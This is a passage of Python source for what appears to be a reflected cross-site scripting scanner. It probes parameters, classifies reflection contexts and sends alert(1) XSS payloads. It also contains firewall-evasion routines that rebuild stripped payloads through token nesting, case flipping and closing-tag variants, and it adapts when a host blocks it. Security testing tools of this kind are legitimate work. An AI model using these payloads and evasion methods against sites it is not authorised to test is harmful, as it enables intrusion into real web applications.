from __future__ import annotations

import hashlib
import uuid
import html as html_mod
import concurrent.futures as cf
import difflib
import itertools
import re
import sys
import threading
import time
from urllib.parse import parse_qsl, quote, unquote, urljoin, urlsplit

from . import crlf as crlf_mod
from . import (adapt, detect, domtaint, harvest, mutate, params, payloads, refine,
               runlog, transport, waf)

DOM_HASH_SOURCES = ("location.hash", "location.href", "document.url",
                    "document.documenturi")


def _contexts_from(refs):
    out = []
    for r in refs:
        c = r["context"]
        if c != "none" and c not in out:
            out.append(c)
    return out


NON_EXECUTABLE_CONTEXTS = ("json_reflection", "encoded", "none")


def _finding(method, url, param, refs, char_map, working, status, body, mk):
    best = refs[0]["context"] if refs else "none"
    best_confirmed = refs[0]["confirmed"] if refs else False
    executable = best not in NON_EXECUTABLE_CONTEXTS
    if best == "json_reflection":
        severity = "medium"
    elif best == "encoded":
        severity = "low"
    else:
        severity = "high"
    if working and executable:
        confidence = "confirmed"
    elif best == "json_reflection":
        confidence = "non-executable"
    else:
        confidence = "reflected"
    return {
        "url": url,
        "param": param,
        "method": method,
        "context": best,
        "contexts": _contexts_from(refs),
        "char_map": "".join(c for c, ok in char_map.items() if ok),
        "status": status,
        "payload": (working[0] if working else payloads.CONTEXT_PAYLOAD.get(best)),
        "working_payloads": working[:20],
        "evidence": detect.evidence(body, mk),
        "severity": severity,
        "confidence": confidence,
        "how": "raw-injection" if working else "reflected-context",
        "verified": False,
    }


ALL_PAYLOAD_CONTEXTS = ("html", "attribute", "attribute_unquoted", "script",
                        "uri", "rcdata", "style", "comment", "json_reflection",
                        "event_handler", "srcdoc")

PARAM_BUDGET = None
DEFAULT_PARAM_BUDGET = 600
SILENT_BUDGET = 160
TRANSPORT_MAX = 8
TRANSPORT_BLOCK_MAX = 10
TRANSPORT_GATE = 5
WAF_GATE = "<svg onload=alert(1)>"
WAF_STREAK = 20
WAF_STREAK_HOT = 6
WAF_HOT_AFTER = 2
_WAF_CUTS = {}
WAF_RETRY_WAIT = 300.0
BLOCK_WHY = ("waf-taban-engeli", "kapali-sayfa")
_WAF_T = {}
RECALL_PARAM_BUDGET = 3000
SPLIT_GROUPS = ("<", ">", "'", '"', "`", "();/{}=&\\")


def _raw_breakout(char_map, contexts=()):
    if any(char_map.get(c, False) for c in "<>\"'"):
        return True
    return bool(char_map.get("`", False)) and "script" in (contexts or ())


def _block_text(body):
    low = (body or "")[:4000].lower()
    return any(m in low for m in waf.STRONG_BLOCK) or any(m in low for m in waf.BLOCK_MARKERS)


def _is_block(resp, base_code=None):
    if resp is None or not waf.blocked(resp):
        return False
    code = getattr(resp, "status_code", 0)
    if base_code is not None and code == base_code and code in (403, 406, 429):
        try:
            low = (resp.text or "")[:4000].lower()
        except Exception:
            low = ""
        if not any(m in low for m in waf.STRONG_BLOCK) \
                and not any(m in low for m in waf.BLOCK_MARKERS):
            return False
    return True


def _ctype(resp):
    try:
        return (resp.headers.get("Content-Type", "") or "").split(";")[0].strip().lower()
    except Exception:
        return ""


def _payload_stream(contexts, payloads_list, char_map, evade, recall, broaden):
    primary = list(contexts)
    added = []
    if recall or broaden:
        added = [c for c in ALL_PAYLOAD_CONTEXTS if c not in primary]
    for ctx in primary:
        for p in payloads.for_context(ctx, payloads_list, char_map=char_map, evade=evade):
            yield ctx, p
    for ctx in added:
        for p in payloads.for_context(ctx, base=[], char_map=char_map, evade=evade):
            yield ctx, p


def _probe_payloads(client, send, payloads_list, contexts, char_map, evade,
                    recall=False, broaden=False, prefix="", require_tag=False,
                    keep=None, budget=None, stats=None, base_code=None, host=None,
                    canary=None, scout_ok=True, skip=None, tried_out=None):
    main_work = []
    scout_work = []
    main_tried = set()
    scout_tried = set()
    cache = {}
    scouted = set()
    noted = []
    learned = []
    st = stats if stats is not None else {}
    box = {"blocked": 0, "streak": 0, "sent": 0, "main_sent": 0, "main": True,
           "run": 0, "checked": 0, "gap": adapt.CANARY_AFTER}
    hot = host is not None and _WAF_CUTS.get(host, 0) >= WAF_HOT_AFTER
    cut_at = WAF_STREAK_HOT if hot else WAF_STREAK
    limit = DEFAULT_PARAM_BUDGET if budget is None else budget
    if not payloads_list:
        return main_work, 0
    gen = _payload_stream(contexts, payloads_list, char_map, evade, recall, broaden)
    use_adapt = adapt.ENABLED and host is not None and scout_ok
    can_scout = use_adapt and adapt.scout_allowed(host)
    if use_adapt and not can_scout:
        st["scout_paused"] = True
    scout = None

    def start_scout():
        key = (tuple(contexts), tuple(sorted(char_map.items())), bool(recall),
               bool(broaden), id(payloads_list), len(payloads_list))
        pool = _SCOUT_POOLS.get(key)
        if pool is None:
            pool = list(itertools.islice(
                _payload_stream(contexts, payloads_list, char_map, True, recall, broaden),
                adapt.MATERIALIZE))
            if len(_SCOUT_POOLS) >= 64:
                _SCOUT_POOLS.clear()
            _SCOUT_POOLS[key] = pool
        if keep is not None:
            pool = [it for it in pool if keep(it[1], it[0])]
        sc = adapt.Scout(pool, host)
        st["scout_families"] = sc.families()
        if sc.skipped_dead:
            st["scout_dead"] = len(sc.skipped_dead)
        return sc

    def record(p, pr, scouting):
        box["sent"] += 1
        st["sent"] = box["sent"]
        cache[p] = pr
        dropw = pr is None and bool(box.get("drop_waf"))
        soft = (pr is None and not dropw) or getattr(pr, "status_code", None) == 429
        is_block = _blocked_resp(pr, base_code)
        if is_block:
            box["run"] += 1
            if pr is not None or dropw:
                box["blocked"] += 1
            if host is not None:
                if pr is not None or dropw:
                    _WAF_T[host] = time.time()
                if use_adapt and not soft and not box.get("mute"):
                    fam = adapt.family(p)
                    adapt.note(host, fam, "block")
                    noted.append(fam)
                    adapt.learn(host, p, True)
                    learned.append(p)
                if scouting:
                    adapt.scout_blocked(host)
        else:
            box["run"] = 0
            box["checked"] = 0
            if use_adapt:
                adapt.learn(host, p, False)
                if scout is not None:
                    adapt.note(host, adapt.family(p), "pass")
        return is_block and not soft

    def landed(p, ctxs, pr):
        if pr is None or _is_block(pr, base_code):
            return False
        try:
            body = pr.text
        except Exception:
            return False
        ct = pr.headers.get("Content-Type", "")
        return any(_payload_landed(body, p, c, require_tag=require_tag, ct=ct) for c in ctxs)

    def main_streak(pr):
        if pr is None:
            box["drops"] = box.get("drops", 0) + 1
            if box["drops"] == DROP_CHECK and canary is not None \
                    and not box.get("drop_waf"):
                alive = send(canary)
                if alive is not None and not _is_block(alive, base_code):
                    box["drop_waf"] = True
                    st["drop_waf"] = True
                    box["streak"] += box["drops"] - 1
                else:
                    st["host_down"] = True
                    box["main"] = False
                    return
            if not box.get("drop_waf"):
                return
        elif not _is_block(pr, base_code):
            box["streak"] = 0
            box["drops"] = 0
            return
        else:
            box["drops"] = 0
        box["streak"] += 1
        if cut_at and box["streak"] >= cut_at and not main_work:
            st["waf_cutoff"] = box["streak"]
            if host is not None:
                _WAF_CUTS[host] = _WAF_CUTS.get(host, 0) + 1
            box["main"] = False

    def main_step(ctx, p0):
        saw_block = False
        cands = [p0]
        if prefix and not p0.startswith(prefix) and ("<" in p0 or '"' in p0 or "'" in p0):
            cands.append(prefix + p0)
        for p in cands:
            if not box["main"]:
                break
            if (ctx, p) in main_tried or p in main_work:
                continue
            main_tried.add((ctx, p))
            if keep is not None and not keep(p, ctx):
                continue
            if skip is not None and p in skip:
                continue
            if tried_out is not None:
                tried_out.add(p)
            if p in cache:
                pr = cache[p]
                if p in scouted:
                    scouted.discard(p)
                    box["main_sent"] += 1
                    main_streak(pr)
                    saw_block = saw_block or _is_block(pr, base_code)
            else:
                if limit and box["main_sent"] >= limit:
                    st["budget_exhausted"] = True
                    box["main"] = False
                    break
                pr = send(p)
                box["main_sent"] += 1
                saw_block = record(p, pr, False) or saw_block
                main_streak(pr)
            if landed(p, [ctx], pr):
                main_work.append(p)
                if host is not None and use_adapt:
                    adapt.note(host, adapt.family(p), "land")
            if len(main_work) >= 20:
                box["main"] = False
        return saw_block

    def scout_step(ctx, p):
        if (ctx, p) in scout_tried or p in scout_work:
            return "skip", False
        scout_tried.add((ctx, p))
        fresh = False
        if p in cache:
            pr = cache[p]
        else:
            pr = send(p)
            fresh = True
            record(p, pr, True)
            scouted.add(p)
        if _blocked_resp(pr, base_code):
            return "block", fresh
        ctxs = [ctx] + [c for c in contexts if c != ctx and (keep is None or keep(p, c))]
        if landed(p, ctxs, pr):
            if p not in main_work:
                scout_work.append(p)
            st.setdefault("scout_landed", adapt.family(p))
            adapt.note(host, adapt.family(p), "land")
            return "land", fresh
        return "pass", fresh

    def scout_shut():
        if canary is None:
            return False
        if box["run"] - box["checked"] < box["gap"]:
            return False
        box["checked"] = box["run"]
        if not _blocked_resp(send(canary), base_code):
            box["gap"] *= 2
            return False
        st["host_blocked"] = box["run"]
        box["mute"] = True
        adapt.forgive(host, noted)
        adapt.unlearn(host, learned)
        del noted[:]
        del learned[:]
        return True

    if can_scout and (evade or adapt.hot(host)):
        scout = start_scout()
    while True:
        moved = False
        if box["main"]:
            nxt = next(gen, None)
            if nxt is None:
                box["main"] = False
            else:
                moved = True
                if main_step(nxt[0], nxt[1]) and scout is None and can_scout:
                    scout = start_scout()
        if len(main_work) >= 20:
            break
        if scout is not None:
            if not adapt.scout_allowed(host):
                st["scout_paused"] = True
                scout_end(scout, st, host)
                scout = None
                can_scout = False
            elif scout_shut():
                scout_end(scout, st, host, shut=True)
                scout = None
                can_scout = False
        if scout is not None and len(scout_work) < 20 and len(main_work) < SCOUT_UNTIL:
            text = scout.probe()
            if text is not None:
                moved = True
                pr = send(text)
                is_block = _blocked_resp(pr, base_code)
                box["sent"] += 1
                st["sent"] = box["sent"]
                st["scout_probes"] = st.get("scout_probes", 0) + 1
                soft = (pr is None and not box.get("drop_waf")) \
                    or getattr(pr, "status_code", None) == 429
                if not (is_block and soft):
                    adapt.learn(host, text, is_block)
                scout.probe_feedback(is_block)
                if is_block:
                    box["run"] += 1
                    box["blocked"] += 1
                    if not soft:
                        learned.append(text)
                    _WAF_T[host] = time.time()
                    adapt.scout_blocked(host)
                else:
                    box["run"] = 0
                    box["checked"] = 0
                continue
            for _ in range(64):
                item = scout.next()
                if item is None:
                    break
                moved = True
                verdict, fresh = scout_step(item[0], item[1])
                scout.feedback(verdict, fresh)
                if verdict != "skip":
                    break
        if not moved:
            break
    if scout is not None:
        scout_end(scout, st, host)
    working = main_work + [p for p in scout_work if p not in main_work]
    return working, box["blocked"]


def scout_end(scout, st, host, shut=False):
    st["scout_sent"] = st.get("scout_sent", 0) + scout.sent
    st["scout_blocked"] = st.get("scout_blocked", 0) + scout.blocks
    if not shut:
        adapt.scout_result(host, scout.blocks, scout.landed_any, scout.passes)


SCOUT_UNTIL = 5
_SCOUT_POOLS = {}


def _blocked_resp(pr, base_code):
    return pr is None or _is_block(pr, base_code)


DROP_CHECK = 4
DROP_MAX = 48


BLOCK_MAX = 48


def _drop_guard(send, box=None):
    box = box if box is not None else {"n": 0, "ok": 0, "blk": 0}

    def guarded(p):
        if box["n"] >= DROP_MAX and box["ok"]:
            box["cut"] = True
            return None
        r = send(p)
        if r is None:
            box["n"] += 1
        else:
            box["ok"] += 1
            if "base" not in box:
                box["base"] = getattr(r, "status_code", None)
            elif _is_block(r, box["base"]):
                box["blk"] = box.get("blk", 0) + 1
        return r

    guarded.drops = box
    return guarded


def _spent(send):
    box = getattr(send, "drops", None) or {}
    return box.get("blk", 0) >= BLOCK_MAX or (box.get("n", 0) >= DROP_MAX and box.get("ok"))


def _drop_finding(f, pr, method, url, param, mk, send):
    box = getattr(send, "drops", None)
    if not box or not box.get("ok") or box.get("n", 0) < DROP_CHECK:
        return f
    note = ("sunucu bazi yuklerde baglantiyi kesiyor (%d kez)%s; elle incele"
            % (box["n"], ", bu parametrede denemeler yarida birakildi"
               if box.get("cut") else ""))
    if f is None:
        if pr is None or pr.get("mode") != "normal" or not pr.get("refs"):
            return None
        f = _finding(method, url, param, pr["refs"], pr["char_map"], [], pr["status"],
                     pr["body"], pr.get("marker", mk))
        f["how"] = "reflected-behind-waf"
        f["severity"] = "low"
        f["confidence"] = "behind-waf"
    if not f.get("working_payloads"):
        f["waf"] = "connection-dropped"
        f["note"] = ((f.get("note") + "; ") if f.get("note") else "") + note
        f["drop_blocked"] = box["n"]
    return f


_JS_ESC_RE = re.compile(r"\\u00([0-9a-fA-F]{2})|\\x([0-9a-fA-F]{2})")


def _payload_landed(body, p, ctx, require_tag=False, ct=""):
    if require_tag:
        ctl = ct.lower()
        if ctl and not ("html" in ctl or "svg" in ctl or "xml" in ctl):
            return False
    forms = [p]
    if "%" in p:
        d1 = unquote(p)
        if d1 != p:
            forms.append(d1)
            d2 = unquote(d1)
            if d2 != d1:
                forms.append(d2)
    if "&" in p and ";" in p:
        e1 = html_mod.unescape(p)
        if e1 != p:
            forms.append(e1)
    if "\\u00" in p or "\\x" in p:
        j1 = _JS_ESC_RE.sub(lambda m: chr(int(m.group(1) or m.group(2), 16)), p)
        if j1 != p:
            forms.append(j1)
    for f in forms:
        if not detect.payload_lands(body, f, ctx):
            continue
        if require_tag and not detect.TAG_RE.search(f) and ctx not in TAGLESS_LAND_CONTEXTS:
            continue
        return True
    return False


TAGLESS_LAND_CONTEXTS = ("uri", "attribute", "attribute_unquoted", "script")
WAF_EVADE_CONTEXTS = ("html", "attribute", "script", "uri", "encoded")


def _synthetic_refs(contexts):
    return [{"context": c, "confirmed": False, "index": 0, "score": 0}
            for c in contexts]


def _seen_in(marker, txt):
    return (marker in txt) or (marker.lower() in txt.lower())


def _reflecting_marker(send, mk, recall=False):
    shapes = payloads.marker_shapes(mk)
    if not recall:
        shapes = shapes[:1]
    for m in shapes:
        r = send(m)
        if r is None:
            continue
        try:
            rb = r.text
        except Exception:
            continue
        if _seen_in(m, rb):
            return m, r, rb
    return None


def _split_probe(send, mk, recall=False, base_code=None):
    end = detect.end_mark(mk)
    best = None
    cmap = {c: False for c in detect.PROBE_TAIL}
    refs_all = []
    ctype = ""
    seen_ok = False
    for grp in SPLIT_GROUPS:
        r = send(mk + grp + end)
        if r is None or _is_block(r, base_code):
            continue
        try:
            body = r.text
        except Exception:
            continue
        if not _seen_in(mk, body):
            continue
        seen_ok = True
        ct = r.headers.get("Content-Type", "")
        ctype = ctype or _ctype(r)
        sub = detect.align_kinds_for(body, mk, grp)
        for ch in grp:
            if sub.get(ch) == "raw":
                cmap[ch] = True
        refs = detect.reflections(body, mk, ct, recall=recall)
        for ref in refs:
            ref = dict(ref)
            ref["_body"] = body
            ref["_status"] = r.status_code
            refs_all.append(ref)
    if not seen_ok:
        return None
    refs_all.sort(key=lambda x: x["score"], reverse=True)
    body = refs_all[0]["_body"] if refs_all else ""
    status = refs_all[0]["_status"] if refs_all else 0
    refs = [{k: v for k, v in x.items() if not k.startswith("_")} for x in refs_all]
    return {"mode": "normal", "refs": refs, "char_map": cmap, "marker": mk,
            "base_code": base_code, "ctype": ctype,
            "prefix": "", "status": status, "body": body,
            "contexts": _contexts_from(refs), "case_exact": mk in body,
            "confirmed_any": any(r["confirmed"] for r in refs), "split": True}


def _block_kind(resp, body, orig_blocked):
    if getattr(resp, "status_code", 0) == 429 or _block_text(body):
        return "waf-taban-engeli"
    if orig_blocked:
        return "kapali-sayfa"
    return "waf-taban-engeli"


def _dead(why, resp=None):
    return {"mode": "dead", "why": why,
            "status": getattr(resp, "status_code", None) if resp is not None else None}


def _probe_reflection(send, mk, recall=False, allow_shape=True, orig_blocked=None):
    base = send(mk)
    if base is None:
        return _dead("yanit-yok")
    try:
        bbody = base.text
    except Exception:
        return _dead("govde-okunamadi", base)
    natural = mk in (bbody or "") and not _block_text(bbody)
    if waf.blocked(base) and not recall and not natural:
        return _dead(_block_kind(base, bbody, orig_blocked), base)
    base_code = getattr(base, "status_code", None) if natural else None
    prefix = ""
    if allow_shape and not _seen_in(mk, bbody):
        alt = _reflecting_marker(send, mk, recall)
        if alt is not None:
            m = alt[0]
            pos = m.find(mk)
            if 0 < pos <= 3 and m[:pos].isalnum():
                prefix = m[:pos]
            mk, base, bbody = alt
            base_code = (getattr(base, "status_code", None)
                         if mk in (bbody or "") and not _block_text(bbody) else None)

    def _seen(txt):
        return (mk in txt) or (recall and mk.lower() in txt.lower())

    if waf.blocked(base) and recall and not _seen(bbody):
        return _dead(_block_kind(base, bbody, orig_blocked), base)
    reachable = _seen(bbody)
    win = 200 if recall else None
    presp = send(detect.probe_value(mk))
    waf_on_payload = presp is not None and _is_block(presp, base_code)
    if presp is not None and (not waf_on_payload or recall):
        try:
            body = presp.text
        except Exception:
            body = bbody
        ct = presp.headers.get("Content-Type", "")
        refs = detect.reflections(body, mk, ct, recall=recall)
        cmap = detect.char_survival(body, mk, window=win, ci=True)
        status = presp.status_code
        mangled = bool(refs) and not any(r["confirmed"] for r in refs) \
            and detect.char_kinds(body, mk, ci=True) is None
        if (not refs or mangled) and reachable:
            sp = _split_probe(send, mk, recall, base_code)
            if sp is not None and sp["refs"] and (not refs or sp["confirmed_any"]):
                sp["prefix"] = prefix
                return sp
        if recall and not refs and reachable:
            body = bbody
            ct = base.headers.get("Content-Type", "")
            refs = detect.reflections(body, mk, ct, recall=True)
            cmap = detect.char_survival(body, mk, window=win, ci=True)
            status = base.status_code
        return {"mode": "normal", "refs": refs, "base_code": base_code,
                "ctfull": (presp if presp is not None else base).headers.get(
                    "Content-Type", ""),
                "ctype": _ctype(presp if presp is not None else base),
                "char_map": cmap, "marker": mk, "prefix": prefix,
                "status": status, "body": body,
                "contexts": _contexts_from(refs),
                "case_exact": mk in body, "reachable": reachable,
                "bare_status": getattr(base, "status_code", None),
                "confirmed_any": any(r["confirmed"] for r in refs)}
    if reachable:
        sp = _split_probe(send, mk, recall, base_code)
        if sp is not None and sp["refs"]:
            sp["prefix"] = prefix
            sp["waf_split"] = True
            return sp
        contexts = list(WAF_EVADE_CONTEXTS)
        return {"mode": "waf", "refs": _synthetic_refs(contexts),
                "ctype": _ctype(base),
                "char_map": {c: False for c in detect.PROBE_TAIL}, "marker": mk,
                "prefix": prefix,
                "status": getattr(presp, "status_code", base.status_code),
                "body": bbody, "contexts": contexts, "confirmed_any": False}
    return _dead("yansima-yok", base)


def _log_param(pr, method, url, param, verdict, f=None, pstats=None, working=(),
               blocked=0):
    rl = runlog.get()
    if not rl.active:
        return
    try:
        pr = pr or {}
        ev = {"m": method, "u": url, "p": param, "karar": verdict,
              "mode": pr.get("mode"), "kod": pr.get("status")}
        if pr.get("why"):
            ev["neden"] = pr["why"]
        if pr.get("retry"):
            ev["tekrar"] = True
        if pr.get("mode") not in (None, "dead"):
            cm = pr.get("char_map") or {}
            ev["ctx"] = list(pr.get("contexts") or [])
            ev["ham"] = "".join(c for c, v in cm.items() if v)
            ev["ct"] = pr.get("ctype")
            if pr.get("split"):
                ev["split"] = True
            if pr.get("waf_split"):
                ev["waf_split"] = True
            if pr.get("prefix"):
                ev["onek"] = pr["prefix"]
            if pr.get("base_code"):
                ev["taban_kod"] = pr["base_code"]
            if verdict != "bulgu" or (f and f.get("confidence") != "confirmed"):
                sn = runlog.snippet(pr.get("body") or "", pr.get("marker") or "")
                if sn:
                    ev["kesit"] = sn
        if pstats is not None:
            ev["gonderilen"] = pstats.get("sent", 0)
            if pstats.get("budget_exhausted"):
                ev["butce_bitti"] = True
            if pstats.get("waf_cutoff"):
                ev["waf_kesildi"] = pstats["waf_cutoff"]
            if pstats.get("scout_sent"):
                ev["kesif"] = pstats["scout_sent"]
                ev["kesif_engel"] = pstats.get("scout_blocked", 0)
            if pstats.get("scout_landed"):
                ev["gecen_aile"] = pstats["scout_landed"]
            if pstats.get("host_blocked"):
                ev["host_engeli"] = pstats["host_blocked"]
            if pstats.get("scout_paused"):
                ev["kesif_durdu"] = True
        if blocked:
            ev["engellenen"] = blocked
        if working:
            ev["calisan"] = len(working)
            ev["ilk_calisan"] = working[0]
        if f:
            ev["sev"] = f.get("severity")
            ev["conf"] = f.get("confidence")
            ev["how"] = f.get("how")
        rl.event("param", **ev)
    except Exception:
        pass


def _build_finding(pr, method, url, param, mk, payloads_list, send, client, evade,
                   recall=False):
    if not pr or pr.get("mode") == "dead":
        _log_param(pr, method, url, param, (pr or {}).get("why") or "yanit-yok")
        return None
    evade_eff = evade or pr["mode"] == "waf" or bool(pr.get("waf_split"))
    broaden = (not recall) and pr["mode"] == "normal" \
        and _raw_breakout(pr["char_map"], pr.get("contexts") or ())
    pstats = {}
    keep = None
    if pr["mode"] == "normal" and not recall:
        cm = pr["char_map"]
        has_handler = "event_handler" in (pr.get("contexts") or ())

        has_srcdoc = "srcdoc" in (pr.get("contexts") or ())

        def keep(p, ctx, _cm=cm, _h=has_handler, _s=has_srcdoc):
            if _h and ctx == "event_handler" and "<" not in p and ">" not in p:
                return True
            if _s and ctx == "srcdoc":
                return True
            return detect.breaks_survive(p, _cm)
    if pr["refs"]:
        tried = set()
        working, blocked = _probe_payloads(client, send, payloads_list, pr["contexts"],
                                           pr["char_map"], evade_eff, recall,
                                           broaden=broaden,
                                           prefix=pr.get("prefix", ""),
                                           require_tag=pr["mode"] == "waf",
                                           keep=keep, stats=pstats,
                                           base_code=pr.get("base_code"),
                                           host=refine.host(url),
                                           canary=pr.get("marker") or mk,
                                           scout_ok=(method == "GET"),
                                           budget=(PARAM_BUDGET if PARAM_BUDGET is not None
                                                   else (RECALL_PARAM_BUDGET if recall
                                                         else DEFAULT_PARAM_BUDGET)),
                                           tried_out=tried)
        if not working and broaden and not evade_eff and not blocked \
                and not pstats.get("budget_exhausted") and SILENT_BUDGET:
            more, blocked2 = _probe_payloads(client, send, payloads_list, pr["contexts"],
                                             pr["char_map"], True, False,
                                             broaden=False, prefix=pr.get("prefix", ""),
                                             keep=keep, stats={},
                                             base_code=pr.get("base_code"),
                                             host=refine.host(url), scout_ok=False,
                                             budget=SILENT_BUDGET, skip=tried)
            blocked += blocked2
            if more:
                working = more
                pstats["silent_filter"] = True
    else:
        working, blocked = [], 0
    if working and pr["mode"] == "normal" and not recall \
            and "script" in (pr.get("contexts") or ()):
        working = _script_closers(send, pr, working) + list(working)
    if method == "GET" and pr.get("refs") and "javascript" in (
            pr.get("ctfull") or pr.get("ctype") or "").lower():
        transport.note_js_gadget(url, param, pr.get("char_map"))
    elif method == "GET" and pr.get("refs") and "json" in (
            pr.get("ctfull") or pr.get("ctype") or "").lower() \
            and (pr.get("char_map") or {}).get("<"):
        transport.note_json_gadget(url, param)
    if pr["mode"] == "normal":
        if not (pr["confirmed_any"] or working or (recall and pr["refs"])):
            _log_param(pr, method, url, param,
                       "yansidi-kirilma-yok" if pr["refs"] else
                       ("prob-yansimadi" if pr.get("reachable") else "yansima-yok"),
                       pstats=pstats, blocked=blocked)
            return None
        f = _finding(method, url, param, pr["refs"], pr["char_map"], working,
                     pr["status"], pr["body"], pr.get("marker", mk))
        if pstats.get("budget_exhausted"):
            f["budget_exhausted"] = True
        if pstats.get("silent_filter"):
            f["note"] = ("suzgec bazi karakterleri ya da sozcukleri sessizce siliyor; "
                         "donusturulmus yuk silinmeden gecti")
        if pr.get("ctype"):
            f["content_type"] = pr["ctype"]
        if pr.get("split"):
            f["probe"] = "split"
        if pr.get("waf_split"):
            f["waf"] = "payload-blocked"
            if working:
                f["how"] = "waf-evaded"
        if not pr.get("case_exact", True) and f["confidence"] == "confirmed":
            f["confidence"] = "reflected"
            f["how"] = "reflected-casefold"
        if recall and not working and not pr["confirmed_any"]:
            f["how"] = "recall-reflection"
        if blocked and not working:
            f["probe_blocked"] = blocked
        if pstats.get("waf_cutoff"):
            f["waf_cutoff"] = pstats["waf_cutoff"]
        if pstats.get("host_blocked"):
            f["host_blocked"] = pstats["host_blocked"]
        _log_param(pr, method, url, param, "bulgu", f, pstats, working, blocked)
        return f
    f = _finding(method, url, param, pr["refs"], pr["char_map"], working,
                 pr["status"], pr["body"], pr.get("marker", mk))
    f["waf"] = "payload-blocked"
    if pr.get("ctype"):
        f["content_type"] = pr["ctype"]
    if working:
        f["how"] = "waf-evaded"
        f["severity"] = "high"
        f["confidence"] = "confirmed"
    else:
        f["how"] = "reflected-behind-waf"
        f["severity"] = "low"
        f["confidence"] = "behind-waf"
    _log_param(pr, method, url, param, "bulgu", f, pstats, working, blocked)
    return f


TAG_PROBE = '<div title="%s"><a href="%s">%s</a></div>'
TAG_BLIND_MAX = 14
TAG_BLIND_BLOCKS = 3
TAG_BLIND_ORDER = ("img", "svg", "iframe", "script", "body", "a", "div", "details", "input",
                   "object", "embed", "video", "form")
TAG_BLIND_EXTRA = ("<script src=data:,alert(1)></script>",)
_SQUASH_RE = re.compile(r"""[\s"']+""")


def _squash(s):
    return _SQUASH_RE.sub("", s).lower()


def _tag_landed(body, p):
    core = _squash(p).rstrip(">/")
    return len(core) >= 8 and core in _squash(body)


def _tag_blind_set(payloads_list):
    cm = {c: True for c in detect.PROBE_TAIL}
    by = {}
    for p in payloads.for_context("html", payloads_list, char_map=cm, evade=False):
        if not p.startswith("<") or not p.endswith(">"):
            continue
        m = detect.PAYLOAD_TAG_RE.match(p)
        if m:
            by.setdefault(m.group(1).lower(), p)
    out = [by[t] for t in TAG_BLIND_ORDER if t in by]
    for p in TAG_BLIND_EXTRA:
        if p not in out:
            out.append(p)
    return out[:TAG_BLIND_MAX]


def _tag_mode(send, mk, pr, payloads_list):
    if pr is None:
        return None
    if pr.get("mode") == "dead":
        if pr.get("why") != "yansima-yok":
            return None
    elif pr.get("mode") != "normal" or pr.get("refs") or pr.get("reachable"):
        return None
    r = send(TAG_PROBE % (mk, mk, mk))
    if r is None or _is_block(r):
        return None
    try:
        body = r.text or ""
    except Exception:
        return None
    seen = mk in body
    if not seen and r.status_code == pr.get("bare_status", pr.get("status")):
        return None
    working = []
    blocks = 0
    last = (r.status_code, body)
    for p in _tag_blind_set(payloads_list):
        pr2 = send(p)
        if pr2 is None:
            continue
        if _is_block(pr2):
            blocks += 1
            if blocks >= TAG_BLIND_BLOCKS:
                break
            continue
        try:
            txt = pr2.text or ""
        except Exception:
            continue
        ct = _ctype(pr2)
        if ct and not ("html" in ct or "svg" in ct or "xml" in ct):
            continue
        if _tag_landed(txt, p):
            working.append(p)
            last = (pr2.status_code, txt)
    if not working:
        return None
    return {"working": working, "status": last[0], "body": last[1], "probes": seen}


STRIP_TOKENS = ("<script", "</script", "<img", "<svg", "<iframe", "<details", "onerror=",
                "onload=", "ontoggle=", "javascript:", "alert(", "alert")
STRIP_BASES = ("<script>alert(1)</script>", "<img src=x onerror=alert(1)>",
               "<svg onload=alert(1)>", "<details open ontoggle=alert(1)>",
               "<iframe src=javascript:alert(1)>")
STRIP_MAX = 14
STRIP_BLOCKS = 3


def _nest(tok, inner=None):
    k = max(1, len(tok) // 2)
    return tok[:k] + (inner or tok) + tok[k:]


def _flip(tok):
    out = []
    up = True
    for ch in tok:
        out.append(ch.upper() if (ch.isalpha() and up) else ch)
        if ch.isalpha():
            up = not up
    return "".join(out)


def _strip_variants(base, gone):
    here = [t for t in gone if t in base]
    if not here:
        return []
    out = []

    def apply(fn):
        v = base
        for t in sorted(here, key=len, reverse=True):
            v = v.replace(t, "\x00".join(t))
        for t in sorted(here, key=len, reverse=True):
            v = v.replace("\x00".join(t), fn(t))
        if v != base and v not in out:
            out.append(v)

    apply(_nest)
    for u in gone:
        apply(lambda t, _u=u: _nest(t, _u) if t != _u else _nest(t))
    apply(_flip)
    return out


REPAIR_GOALS = {
    "html": ("<svg onload=alert(1)>", "<img src=x onerror=alert(1)>",
             "<script>alert(1)</script>", "<iframe src=javascript:alert(1)>"),
    "attribute": ('"><svg onload=alert(1)>', '" onmouseover=alert(1) x="',
                  "'><svg onload=alert(1)>", "' onmouseover=alert(1) x='"),
    "attribute_unquoted": ("><svg onload=alert(1)>", " onmouseover=alert(1) "),
    "script": ("</script><svg onload=alert(1)>", "${alert(1)}", "';alert(1)//",
               '";alert(1)//'),
    "uri": ("javascript:alert(1)",),
    "comment": ("--><svg onload=alert(1)>",),
}
REPAIR_MAX = 40
REPAIR_BLOCKS = 3
REPAIR_PER_GOAL = 10
_CLOSER_HEAD_RE = re.compile(r"</([A-Za-z]+)>")
_ENC_HINT = ("&lt;", "&gt;", "&quot;", "&#", "&amp;", "\\u00", "\\x", "%3c", "%3e", "%22")


def _echo(body, mk, end, want=None):
    best = None
    a = body.find(mk)
    while a >= 0:
        b = body.find(end, a + len(mk))
        if b < 0:
            break
        seg = body[a + len(mk):b]
        if len(seg) < 400:
            if want is not None and seg == want:
                return seg
            low = seg.lower()
            if best is None or (any(h in best.lower() for h in _ENC_HINT)
                                and not any(h in low for h in _ENC_HINT)):
                best = seg
        a = body.find(mk, a + len(mk))
    return best


def _closer_variants(goal):
    m = _CLOSER_HEAD_RE.match(goal)
    if not m:
        return []
    n = m.group(1)
    rest = goal[m.end():]
    c = "</%s>" % n
    forms = ["</%s>" % n.upper(), "</%s>" % _flip(n), _nest(c), "</%s >" % n,
             "</%s\t>" % n, "</%s/x>" % n, "</%s\n>" % n, "</%s x>" % n]
    return [f + rest for f in forms]


def _repair_variants(goal, echo):
    out = []

    def add(v):
        if v and v != goal and v not in out:
            out.append(v)

    sm = difflib.SequenceMatcher(None, goal, echo, autojunk=False)
    pure = [(i1, i2) for tag, i1, i2, j1, j2 in sm.get_opcodes()
            if tag == "delete" or (tag == "replace" and j2 - j1 <= 1 and i2 - i1 > 2)]

    def build(fn):
        v = []
        last = 0
        for a, b in pure:
            v.append(goal[last:a])
            v.append(fn(goal[a:b]))
            last = b
        v.append(goal[last:])
        return "".join(v)

    if pure:
        add(build(_nest))
        add(build(lambda t: _nest(_nest(t))))
        add(build(mutate._case_mix))
        if any(goal[a:b].isspace() for a, b in pure):
            for sep in ("\t", "\n", "\x0c", "/"):
                add(build(lambda t, _s=sep: _s if t.isspace() else t))
        for a, b in pure:
